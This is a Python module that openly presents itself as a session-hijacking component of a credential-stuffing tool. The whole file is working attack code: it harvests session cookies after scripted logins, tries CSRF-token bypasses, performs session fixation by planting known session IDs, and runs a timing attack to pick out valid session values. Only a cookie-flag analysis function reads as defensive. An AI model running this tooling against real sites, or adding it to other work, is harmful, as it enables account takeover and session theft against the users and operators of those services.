#!/usr/bin/env python3
"""
Session Hijacking Module for Ssophiz Credential Stuffer v5.0
=============================================================
Session attacks: cookie extraction, CSRF bypass, session fixation, timing attacks

Usage:
    from session_attacks import SessionAttacker
    attacker = SessionAttacker()
    cookies = attacker.extract_cookies(login_url, credentials)
"""

import re
import time
import hashlib
import requests
from typing import Dict, List, Optional, Tuple
from datetime import datetime
from urllib.parse import urlparse, parse_qs


class SessionAttacker:
    """Session hijacking and cookie manipulation toolkit"""
    
    def __init__(self, timeout: int = 5, user_agent: str = None):
        self.timeout = timeout
        self.user_agent = user_agent or 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': self.user_agent,
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        })
    
    def extract_cookies(self, url: str, username: str = None, password: str = None,
                        login_data: Dict = None) -> Dict:
        """
        Extract session cookies after login
        
        Args:
            url: Login page URL
            username: Username for login
            password: Password for login
            login_data: Alternative login form data
            
        Returns:
            Dict with extracted cookies and session info
        """
        result = {
            'url': url,
            'cookies': {},
            'session_id': None,
            'csrf_token': None,
            'cookie_flags': {},
            'success': False
        }
        
        # Get login page to extract CSRF token and form fields
        response = self.session.get(url, timeout=self.timeout)
        result['login_page_status'] = response.status_code
        
        # Extract CSRF token from page
        csrf_patterns = [
            r'name="(_?csrf[_token]?)"\s*value="([^"]+)"',
            r'name="authenticity_token"\s*value="([^"]+)"',
            r'data-csrf="([^"]+)"',
            r'csrf_token\s*=\s*"([^"]+)"',
        ]
        
        for pattern in csrf_patterns:
            match = re.search(pattern, response.text)
            if match:
                result['csrf_token'] = match.group(1) if match.lastindex == 1 else match.group(2)
                break
        
        # Prepare login data
        if login_data is None:
            login_data = {
                'username': username or '',
                'password': password or '',
            }
        
        # Add CSRF token if found
        if result['csrf_token']:
            for key in ['_csrf', '_csrf_token', 'csrf_token', 'authenticity_token']:
                login_data[key] = result['csrf_token']
                break
        
        # Submit login
        response = self.session.post(
            url,
            data=login_data,
            allow_redirects=True,
            timeout=self.timeout
        )
        
        result['login_status'] = response.status_code
        result['success'] = response.status_code in [200, 302, 301]
        
        # Extract cookies (iterating the jar yields http.cookiejar.Cookie objects)
        for cookie in self.session.cookies:
            cookie_name = cookie.name
            rest = {k.lower(): v for k, v in getattr(cookie, '_rest', {}).items()}
            cookie_value = cookie.value
            httponly = 'httponly' in rest
            samesite = rest.get('samesite')
            result['cookies'][cookie_name] = {
                'value': cookie_value,
                'domain': cookie.domain,
                'path': cookie.path,
                'secure': cookie.secure,
                'httponly': httponly,
                'samesite': samesite,
            }
            
            # Track session ID
            if 'session' in cookie_name.lower() or 'sid' in cookie_name.lower():
                result['session_id'] = cookie.value
            
            # Track cookie security flags
            result['cookie_flags'][cookie_name] = {
                'secure': cookie.secure,
                'httponly': httponly,
                'samesite': samesite,
            }
        
        # Check for successful login indicators
        result['login_indicators'] = self._check_login_indicators(response.text)
        
        return result
    
    def _check_login_indicators(self, html: str) -> Dict:
        """Check for login success/failure indicators in HTML"""
        indicators = {
            'success': False,
            'failure': False,
            'logged_in': False,
            'logout_link': False,
            'username_visible': False,
        }
        
        html_lower = html.lower()
        
        # Success indicators
        success_patterns = ['welcome', 'dashboard', 'logout', 'sign out', 'my account']
        for pattern in success_patterns:
            if pattern in html_lower:
                indicators['success'] = True
                if pattern in ['logout', 'sign out']:
                    indicators['logout_link'] = True
                if pattern == 'my account':
                    indicators['logged_in'] = True
                break
        
        # Failure indicators
        failure_patterns = ['incorrect', 'invalid', 'wrong', 'failed', 'error']
        for pattern in failure_patterns:
            if pattern in html_lower:
                indicators['failure'] = True
                break
        
        return indicators
    
    def csrf_bypass(self, target_url: str, session_cookie: str = None,
                    csrf_token: str = None) -> Dict:
        """
        Test CSRF token bypass
        
        Args:
            target_url: URL to test CSRF bypass
            session_cookie: Session cookie value
            csrf_token: CSRF token to bypass
            
        Returns:
            Dict with bypass results
        """
        result = {
            'url': target_url,
            'csrf_token_used': csrf_token,
            'bypass_attempts': [],
            'success': False
        }
        
        # Attempt 1: No CSRF token
        headers = {'Content-Type': 'application/x-www-form-urlencoded'}
        if session_cookie:
            headers['Cookie'] = session_cookie
        
        response = self.session.post(
            target_url,
            data={'action': 'test'},
            headers=headers,
            timeout=self.timeout
        )
        result['bypass_attempts'].append({
            'method': 'no_csrf',
            'status': response.status_code,
            'success': response.status_code in [200, 201, 204]
        })
        
        # Attempt 2: Empty CSRF token
        response = self.session.post(
            target_url,
            data={'action': 'test', '_csrf': ''},
            headers=headers,
            timeout=self.timeout
        )
        result['bypass_attempts'].append({
            'method': 'empty_csrf',
            'status': response.status_code,
            'success': response.status_code in [200, 201, 204]
        })
        
        # Attempt 3: Null CSRF token
        response = self.session.post(
            target_url,
            data={'action': 'test', '_csrf': 'null'},
            headers=headers,
            timeout=self.timeout
        )
        result['bypass_attempts'].append({
            'method': 'null_csrf',
            'status': response.status_code,
            'success': response.status_code in [200, 201, 204]
        })
        
        # Check if any bypass worked
        for attempt in result['bypass_attempts']:
            if attempt['success']:
                result['success'] = True
                break
        
        return result
    
    def session_fixation(self, target_url: str, fixed_session: str,
                         username: str, password: str) -> Dict:
        """
        Session fixation attack: set known session before login
        
        Args:
            target_url: Login URL
            fixed_session: Known session ID to fix
            username: Username for login
            password: Password for login
            
        Returns:
            Dict with fixation results
        """
        result = {
            'url': target_url,
            'fixed_session': fixed_session,
            'before_login_session': None,
            'after_login_session': None,
            'fixation_success': False
        }
        
        # Create new session with fixed session ID
        session = requests.Session()
        session.headers.update({'User-Agent': self.user_agent})
        
        # Set fixed session cookie
        session.cookies.set('session', fixed_session, domain=urlparse(target_url).netloc)
        session.cookies.set('sessionId', fixed_session, domain=urlparse(target_url).netloc)
        session.cookies.set('PHPSESSID', fixed_session, domain=urlparse(target_url).netloc)
        
        # Get session ID before login
        for cookie in session.cookies:
            if 'session' in cookie.name.lower():
                result['before_login_session'] = cookie.value
                break
        
        # Login with fixed session
        response = session.post(
            target_url,
            data={'username': username, 'password': password},
            allow_redirects=True,
            timeout=self.timeout
        )
        
        # Get session ID after login
        for cookie in session.cookies:
            if 'session' in cookie.name.lower():
                result['after_login_session'] = cookie.value
                break
        
        # Check if session ID remained the same
        result['fixation_success'] = (
            result['before_login_session'] == result['after_login_session'] == fixed_session
        )
        
        result['login_status'] = response.status_code
        result['logged_in'] = self._check_login_indicators(response.text)['success']
        
        return result
    
    def timing_attack(self, url: str, test_values: List[str],
                      cookie_name: str = 'session') -> Dict:
        """
        Session timing attack: measure response times to detect valid sessions
        
        Args:
            url: URL to test
            test_values: List of session values to test
            cookie_name: Session cookie name
            
        Returns:
            Dict with timing analysis
        """
        result = {
            'url': url,
            'cookie_name': cookie_name,
            'timing_data': [],
            'fastest_session': None,
            'fastest_time': float('inf'),
            'analysis': {}
        }
        
        for test_value in test_values:
            session = requests.Session()
            session.headers.update({'User-Agent': self.user_agent})
            session.cookies.set(cookie_name, test_value)
            
            # Measure response time
            start = time.time()
            try:
                response = session.get(url, timeout=self.timeout)
                elapsed = time.time() - start
                
                result['timing_data'].append({
                    'session': test_value,
                    'time_ms': elapsed * 1000,
                    'status_code': response.status_code
                })
                
                # Track fastest response (might indicate valid session)
                if elapsed < result['fastest_time']:
                    result['fastest_time'] = elapsed
                    result['fastest_session'] = test_value
                    
            except requests.RequestException as e:
                result['timing_data'].append({
                    'session': test_value,
                    'error': str(e)
                })
        
        # Analyze timing data
        times = [d['time_ms'] for d in result['timing_data'] if 'time_ms' in d]
        if times:
            result['analysis'] = {
                'min_time_ms': min(times),
                'max_time_ms': max(times),
                'avg_time_ms': sum(times) / len(times),
                'time_variance': max(times) - min(times)
            }
        
        return result
    
    def analyze_cookie_security(self, cookies: Dict) -> Dict:
        """
        Analyze cookie security flags
        
        Args:
            cookies: Dict of cookie names to cookie info
            
        Returns:
            Dict with security analysis
        """
        result = {
            'total_cookies': len(cookies),
            'session_cookies': 0,
            'security_issues': [],
            'recommendations': []
        }
        
        for cookie_name, cookie_info in cookies.items():
            is_session = 'session' in cookie_name.lower() or 'auth' in cookie_name.lower()
            if is_session:
                result['session_cookies'] += 1
            
            # Check security flags
            flags = cookie_info.get('cookie_flags') or cookie_info
            
            if is_session:
                if not flags.get('secure', True):
                    result['security_issues'].append(
                        f"Session cookie '{cookie_name}' missing Secure flag"
                    )
                    result['recommendations'].append(
                        f"Set Secure flag on '{cookie_name}'"
                    )
                
                if not flags.get('httponly', True):
                    result['security_issues'].append(
                        f"Session cookie '{cookie_name}' missing HttpOnly flag"
                    )
                    result['recommendations'].append(
                        f"Set HttpOnly flag on '{cookie_name}'"
                    )
                
                samesite = flags.get('samesite')
                if not samesite or samesite.lower() == 'none':
                    result['security_issues'].append(
                        f"Session cookie '{cookie_name}' missing SameSite attribute"
                    )
                    result['recommendations'].append(
                        f"Set SameSite=Strict or SameSite=Lax on '{cookie_name}'"
                    )
        
        return result


# Example usage
if __name__ == '__main__':
    attacker = SessionAttacker()
    
    # Extract cookies from login
    print("Extracting session cookies...")
    cookies = attacker.extract_cookies(
        'http://localhost:3000/login',
        username='testuser',
        password='testpass'
    )
    print(f"Session ID: {cookies.get('session_id')}")
    print(f"CSRF Token: {cookies.get('csrf_token')}")
    
    # Analyze cookie security
    print("\nCookie security analysis:")
    analysis = attacker.analyze_cookie_security(cookies.get('cookies', {}))
    print(f"Issues found: {len(analysis['security_issues'])}")
    for issue in analysis['security_issues']:
        print(f"  - {issue}")
